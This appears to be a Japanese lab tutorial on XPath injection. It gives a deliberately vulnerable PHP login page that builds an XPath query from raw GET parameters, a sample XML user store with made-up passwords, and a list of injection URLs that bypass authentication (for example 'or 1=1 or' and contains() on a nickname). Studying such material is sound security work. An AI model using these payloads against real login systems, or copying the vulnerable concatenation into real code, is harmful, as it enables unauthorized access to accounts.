# XPathインジェクション/XPath Injection

Xpath インジェクションによってパスワード認証をバイパスする

## 脆弱なソースコード(php)

```
<form method="get" action="">usage:?user=user1&pass=pass<br>
<br>
Please login<br>
username<input name="user" type="text" value=""><br>
password<input name="pass" type="password" value=""><br>
<input type="submit" value="login">
</form>

<?php
$doc = new DOMDocument;
$doc->load('xpath-account2.xml');

$xpath = new DOMXPath($doc);

if($user=filter_input(INPUT_GET, 'user')){
    //ログインすると名前を取り出す
    $nodelist = $xpath->query('/UserInfo/User[ID/text()="'.$user.'" and Password/text()="'.filter_input(INPUT_GET, 'pass').'"]/ID');
    if ($nodelist->length) {
        echo "Login Successful!<br>";
        $user = $nodelist->item(0)->nodeValue;
        echo "User <b>" .$user. "</b> is login<br>";
        $nodelist = $xpath->query('/UserInfo/User[ID/text()="'.$user.'"]/Name');
        $name = $nodelist->item(0)->nodeValue;
        echo "Welcome " . $name.' -san<br>';

    } else {
        echo "username or password is wrong".PHP_EOL;
    }
}else{
    echo ('username and password required');
}
?>

```

## 読み込まれるXMLデータベース

```
<?xml version="1.0" encoding="UTF-8"?>
<UserInfo>
 <User>
<ID>yamada@abcde.co.jp</ID>
<Password>taro1234</Password>
<Name>山田太郎</Name>
<NickName>Taro太郎</NickName>
<Address>東京都品川区・・・</Address>
</User>
<User>
<ID>j_taka@fghijk.com</ID>
<Password>j_taka7777</Password>
<Name>高橋次郎</Name>
<NickName>Jiro次郎</NickName>
<Address>東京都渋谷区・・・</Address>
</User>
<User>
<ID>hana_suzu@lmno.com</ID>
<Password>hnkszk5678</Password>
<Name>鈴木花子</Name>
<NickName>Hanako花子</NickName>
<Address>東京都新宿区・・・</Address>
</User>
</UserInfo>

```

## 攻撃方法

### 基本的に先頭ユーザーでログインする模様

## 雑にログイン

`xpath-01.php?user="+or+1]%00&pass=`

### 1人目のユーザーでログイン

`xpath-01.php?user=user1&pass="or+1=1+or"`

`xpath-01.php?user=user1&pass="or+true()+or"`

`xpath-01.php?user="or+1=1+or"&pass=`

## ユーザー名を知っているユーザーでログイン

`xpath-01.php?user=hana_suzu@lmno.com"+or+"&pass=1`

`xpath-01.php?user=yamada@abcde.co.jp"+or+"1"="2&pass=`

## NicknameにJiroが含まれるユーザーでログイン

`/xpath-01.php?user="or+contains(NickName,%27Jiro%27)+or"&pass=`
